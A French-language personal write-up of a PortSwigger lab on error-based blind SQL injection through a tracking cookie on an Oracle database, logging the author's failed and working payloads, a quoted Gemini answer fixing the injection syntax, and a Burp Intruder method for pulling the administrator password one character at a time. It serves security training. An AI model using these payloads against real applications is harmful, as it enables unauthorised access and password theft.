---
type: writeup
plateforme: PortSwigger
sujet: "[[SQL injection]]"
niveau: practitioner
difficulte: practitioner
statut: termine
aide: aide de l'IA
date: 2026-12-01
tags:
  - type/writeup
  - portswigger
---
# Sans titre

> [!question] Objectif du lab
> <!-- colle l'énoncé du lab -->
> This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.
> 
> The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows. If the SQL query causes an error, then the application returns a custom error message.
> 
> The database contains a different table called `users`, with columns called `username` and `password`. You need to exploit the blind SQL injection vulnerability to find out the password of the `administrator` user.
> 
> To solve the lab, log in as the `administrator` user.

## 1. Analyse
- **Fonctionnalité ciblée** : Le tracking ID cookie est vulnérable a une injection SQL
- **Point d'entrée / paramètre** : le cookie 
- **Hypothèse** : 

## 2. Démarche
<!-- requêtes Burp clés, ce que tu as testé, ce qui n'a PAS marché et pourquoi -->
On cherche à savoir si le champ est vulnérable ou non
```http
tT9sE2rtBuxG27Jz'AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a') ='a
```
ça me renvoie une erreur 500 ce qui n'est pas normale ça devrait me renvoyer 'a' ='a' qui est vrai est donc la page normale 
1èr erreur : Il manquer le `END` dans ma requête 
```SQl
tT9sE2rtBuxG27J' AND (SELECT CASE WHEN (1=2) THEN 1/0 ELSE 'a' END)='a
```

J'ai réussis a avoir une 200 avec ce code : 
```http
tT9sE2rtBuxG27J' AND '1'='2 
```
Ce qui est normale car le END est simplement ignoré mais ça veut dire que dans mon select il doit y avoir une erreur 

>[!DEBUG] ETAPE DE DEBUG
>- Tester sans `'` juste le cookie -> 200
>- Tester avec 1 `'` -> 500
>- Tester avec 2 `''` -> 200

J'ai tester s'il accepter les parenthèse avec une requête : 
```http
tT9sE2rtBuxG27Jz' AND ('1')='1
```
ça à marcher l'erreur n'est pas la 

avec le SELECT : 
```SQL 
tT9sE2rtBuxG27Jz' AND (SELECT '1')='1
```
Renvoie une erreur 500 

j'ai alors tester avec FROM dual à la fin : 
```SQL
tT9sE2rtBuxG27Jz' AND (SELECT '1' FROM dual)='1
```
Renvoie une 200 donc ça marche bien on a donc une BDD en oracle voir [[https://portswigger.net/web-security/sql-injection/cheat-sheet|cheatsheet injection SQL]]

```SQL
tT9sE2rtBuxG27Jz' AND (SELECT CASE WHEN ('1'='2') THEN TO_CHAR(1/0) ELSE 'a' FROM dual)='a
```
Ne marche toujours pas  

j'ai demandé à L'ia et je suis juste bête j'ai oublié le `END`

```SQL
tT9sE2rtBuxG27Jz'AND (SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a
```
Renvoie bien un 200 ENFINNNNNN

J'aimerais bien tester petit a petit pour voir a quel moment la requête plante donc j'aimerais bien tester juste un `SELECT username='administrator' FROM users` il me faut une condition et qu'elle soit fausse :
```SQL
G5ZppmcCqLH5Xfek'AND (SELECT CASE WHEN SUBSTR(username,1,1) > z THEN TO_CHAR(1/0) ELSE 'a'='a
```

Version corriger (ne marche toujours pas ) : 
```sql 
G5ZppmcCqLH5Xfek'AND (SELECT CASE WHEN SUBSTR(username,1,1) > z THEN TO_CHAR(1/0) ELSE 'a'END FROM users)='a
```
ça ne marche pas alors que je suis sur du username, il y a donc une erreur dans ma requête
Je vais demander a gemini s'il y a une erreur de syntaxe ou quelque chose : 
alors il ma dit : ERREUR de syntaxe, il manque les guillemet autour du `z` et deuxièmement il me dit que si dans la BDD il y avais plusieur resultat alors ça provoquerais une erreur il faut rajouter une clause WHERE : 
la réponse de gémini : 
```plaintext
(SELECT CASE WHEN (SUBSTR(username,1,1) > z) THEN TO_CHAR(1/0) ELSE 'a' END FROM users)='a y a t'il une erreur de syntaxe dans cette requête ?

**Oui, cette requête contient plusieurs erreurs de syntaxe**, notamment au niveau des guillemets et de la structure globale.

Voici le détail des problèmes identifiés (en supposant qu'il s'agit d'une injection SQL de type _Blind SQL Injection_ basée sur les erreurs, typique d'Oracle) :

- **Guillemets manquants sur le caractère de comparaison.** Dans `SUBSTR(username,1,1) > z`, la lettre `z` n'est pas entourée de guillemets simples (`'z'`). Le moteur SQL va l'interpréter comme un nom de colonne plutôt que comme une chaîne de caractères.
- **Guillemet non fermé à la fin.** La chaîne `='a` à la toute fin n'a pas de guillemet fermant (`='a'`). _(Note : dans le contexte d'une injection SQL, ce guillemet manquant peut être volontaire si l'application ajoute elle-même le guillemet final)._
- **Requête incomplète.** Cette expression est une condition (qui renvoie vrai ou faux) et non une requête SQL autonome. Elle doit être intégrée dans une clause `WHERE` ou `AND` d'une requête principale pour être valide.
- **Risque d'erreur de sous-requête (multi-lignes).** Si la table `users` contient plus d'une ligne, la sous-requête `(SELECT ... FROM users)` renverra plusieurs résultats, ce qui provoquera une erreur d'exécution lors de la comparaison avec `='a'`. Il faut cibler un utilisateur précis avec un `WHERE` (ex: `WHERE username='administrator'`).

Version corrigée (pour une condition `AND`)

Si vous l'intégrez dans une requête existante (par exemple sur Oracle), la syntaxe correcte ressemblerait à ceci :

AND (SELECT CASE WHEN (SUBSTR(username,1,1) > 'z') THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator') = 'a'

Utilisez le code avec précaution.

Si vous souhaitez adapter cette syntaxe, précisez-moi :

- Le **SGBD ciblé** (Oracle, PostgreSQL, MySQL, SQL Server...)
- Le **contexte d'exécution** (requête autonome ou injection dans un paramètre existant)

Je pourrai vous fournir la formulation exacte.
```
Et cette requête précise marchje bien :

```SQL
G5ZppmcCqLH5Xfek'AND (SELECT CASE WHEN (SUBSTR(username,1,1) > 'z') THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a
```
Il faut l'adapter pour le password maintenant :
```SQL
(SELECT CASE WHEN (SUBSTR(password,1,1) > 'z') THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a
```
C'est une requête qui marche.

Pour aller un peu plus vite j'aimerais bien tester l'intruder je vais donc essayer ça : 
Pour l'intruder je vais envoyer : 
```SQL 
AND (SELECT CASE WHEN (SUBSTR(password,1,1) = 'k') THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a
```
Qui remplace le `>` par un `'='`  dès que je reçoit une erreur 500 c'est que c'est la bonne lettre sauf pour le `a` et sq'il y a que le `a` en erreur 500 c'est que c'est forcemment le `a` 


Test intruder : 

![[Pasted image 20261203085329.png]]

Résultat toute les lettre apres K sont en 200, je vais imaginer pour l'instant que c'est K la réponse et je vais remettre le `>` car je pense que  dès que j'ai une 200 c'est que j'ai la bonne lettre : 
![[Pasted image 20261203090007.png]]
quand on a > c'est erreur donc quand la lettre est > a on renvoie 1/0

Pour que l'intruder soit efficace il faut qu'il change la lettre en premier avant sa position pour ça j'ai simplement inversé la requête : 
```SQL
AND (SELECT CASE WHEN ('b'< SUBSTR(password,1,1) ) THEN TO_CHAR(1/0) ELSE 'a' END FROM users WHERE username='administrator')='a
```

Je me suis trompé, on cherche le premier caractère qui renvoie 200 et pas le dernier de 500 :


**aide de l'IA :**

`'b' < SUBSTR(password,1,1)` se lit : **"le caractère cherché est-il _après_ 'b' dans l'alphabet ?"** (strictement plus grand que 'b').

Donc :

- **500** = le caractère est **plus grand** que ta lettre de test
- **200** = le caractère est **plus petit ou égal** à ta lettre de test

Ce n'est **pas** un test d'égalité — c'est un test d'**ordre** (plus grand / plus petit). Du coup, plusieurs lettres renvoient 500, pas une seule.

### Exemple concret (disons que le vrai caractère est `d`)

|Lettre testée|`'X' < 'd'` ?|Réponse|
|---|---|---|
|`a`|vrai|**500**|
|`b`|vrai|**500**|
|`c`|vrai|**500**|
|`d`|faux (`d < d` = non)|**200** ← ça bascule ici|
|`e`|faux|200|

Tu vois le souci de ton hypothèse ? Le **dernier qui renvoie 500**, c'est `c`... mais le caractère cherché, c'est `d`. Tu es décalé d'un cran. 😉


Password finale avec erreur de base :  : bl24d1ghp4r    4  0  h  3  s  9  2  r  j

Password finale avec la logique du 200 : cm35e2hiq5s51i4ta3sk

## 3. Payload / exploit final
```

```

## 4. Pourquoi ça marche
<!-- l'explication côté serveur, avec tes mots -->


## 5. Ce que j'ai appris
- Utilisation de intruder 
- utiliser le mode cluster bomb si on a 2 payload différent 
- Il ne faut pas forcemment faire un SELECT avec username et password quand on connais l'un des 2 la clause WHERE est important ! j'ai perdu 4 heure a cause de sa 
- Il faut faire attention au sens des chevron et prendre le premier a 200 les chevrons sont strict c'est important 

- [ ] Note [[SQL injection]] enrichie (variante, payload, détection)
- [ ] 1-2 flashcards ajoutées

> [!info] Propriété `aide` : `seul` · `indice` · `solution` — sois honnête, les labs non faits seul reviennent dans « À refaire » sur [[PortSwigger]].

## Flashcards
#flashcards/web

